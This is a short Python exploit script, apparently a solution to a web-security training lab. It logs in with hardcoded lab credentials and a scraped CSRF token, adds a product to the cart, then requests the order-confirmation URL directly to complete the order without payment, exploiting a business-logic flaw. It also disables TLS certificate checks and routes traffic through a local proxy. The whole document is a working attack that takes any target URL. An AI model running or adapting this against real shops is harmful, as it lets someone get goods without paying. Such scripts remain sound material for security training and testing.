import requests
import sys
import urllib3
import urllib
from bs4 import BeautifulSoup
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def get_csrf_token(s,url):
	r=s.get(url+'/login',verify=False,proxies=proxies)
	soup=BeautifulSoup(r.text,'html.parser')
	csrf=soup.find("input")['value']
	return csrf

def business_logic_flaw(s,url):
	csrf=get_csrf_token(s,url)
	data={'csrf':csrf,'username':'wiener','password':'peter'}
	r=s.post(url+'/login',data=data,verify=False,proxies=proxies)
	if "Log out" in r.text:
		data={'productId':'1','redir':'PRODUCT','quantity':'1'}
		r=s.post(url+'/cart',data=data,verify=False,proxies=proxies)
		response=s.get(url+'/cart/order-confirmation?order-confirmed=true', verify=False, proxies=proxies)
		if "Congratulations" in response.text:
			print("[+] Congratulations ordered Lightweight l33t Leather Jacket successfully")
		else:
			print("[-] Exploit failed")
			sys.exit(-1)
	else:
		print("[-] Failed login was not successful")
		sys.exit(-1)

if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[-] Usage python3 {sys.argv} https://vlunerablewebsite.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	business_logic_flaw(s,url)

